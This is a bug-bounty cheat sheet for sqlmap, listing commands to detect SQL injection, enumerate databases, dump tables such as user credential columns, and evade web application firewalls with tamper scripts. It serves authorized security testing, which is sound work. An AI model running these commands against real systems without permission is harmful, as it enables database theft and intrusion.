# SQLMap Cheat Sheet for Bug Bounties

## Basic Usage

Test a GET parameter:
sqlmap -u "https://target.com/page.php?id=1"

Test a specific parameter:
sqlmap -u "https://target.com/page.php?id=1&cat=2" -p id

Test a POST request from Burp:
sqlmap -r request.txt

Specify the parameter:
sqlmap -r request.txt -p coupon_code

---
## Detection Options

Increase testing intensity:
--level=5 --risk=3

- `--level`
    - 1 = quick
    - 5 = tests more headers, cookies, etc.
- `--risk`
    - 1 = safer payloads
    - 3 = more intrusive payloads

Example:
sqlmap -r request.txt --level=5 --risk=3

---

## Database Enumeration

List databases:
--dbs

Choose a database:
-D database_name

List tables:
--tables

List columns:
-T users --columns

Dump a table:
-T users --dump

Dump specific columns:
-T users -C username,password --dump

---

## Current Information

Current database:
--current-db

Current user:
--current-user

Current DBMS:
--banner

Privileges:
--privileges

Roles:
--roles

Hostname:
--hostname

---

## Cookies

Supply cookies:
--cookie="PHPSESSID=abc123"
Or include them in the Burp request.

---

## Authentication

HTTP Basic:
--auth-type Basic
--auth-cred admin:password

Bearer Token:
-H "Authorization: Bearer TOKEN"

---

## Custom Headers

-H "X-Forwarded-For: 127.0.0.1"
Multiple headers:

-H "Header1: value"
-H "Header2: value"

---

## User-Agent

Randomize:
--random-agent

Custom:
--user-agent="Mozilla/5.0 ..."

---

## Batch Mode

Skip interactive prompts:
--batch
Useful for automation.

---

## Speed

Use multiple threads:
--threads=10

Adjust timeout:
--timeout=20

Retries:
--retries=5

---

## Fresh Session

Ignore cached results:
--flush-session

---

## Tamper Scripts

List available:
sqlmap --list-tampers
Example:
--tamper=space2comment
Multiple:
--tamper=space2comment,charencode

Only use tamper scripts when needed (e.g., WAF evasion during an authorized assessment), not by default.

---

## Techniques

Specify which SQLi techniques to test:
--technique=BEUSTQ

Meaning:
- `B` Boolean-based
- `E` Error-based
- `U` UNION
- `S` Stacked queries
- `T` Time-based
- `Q` Inline queries

Example:
--technique=BEU

---

## DBMS

If known:
--dbms=mysql

Other examples:
- mysql
- postgresql
- mssql
- oracle
- sqlite

---

## Verbosity

-v 3
Levels:
- 1 basic
- 3 payloads
- 6 HTTP requests
- 7 responses

---

## Crawl

Crawl links:
--crawl=2

---

## Forms
Automatically detect forms:

--forms

---

## Save Traffic

Save requests:
-t traffic.log

---

## Output Directory

--output-dir=results

---

## Common Workflows

### Test a GET parameter
sqlmap -u "https://target.com/item?id=1" -p id

### Test a POST request
sqlmap -r request.txt

### Enumerate a database
sqlmap -r request.txt --dbs
sqlmap -r request.txt -D appdb --tables
sqlmap -r request.txt -D appdb -T users --columns

### Dump specific data

sqlmap -r request.txt \
-D appdb \
-T users \
-C username,email \
--dump

### Authenticated testing

sqlmap -r request.txt \
--cookie="session=..."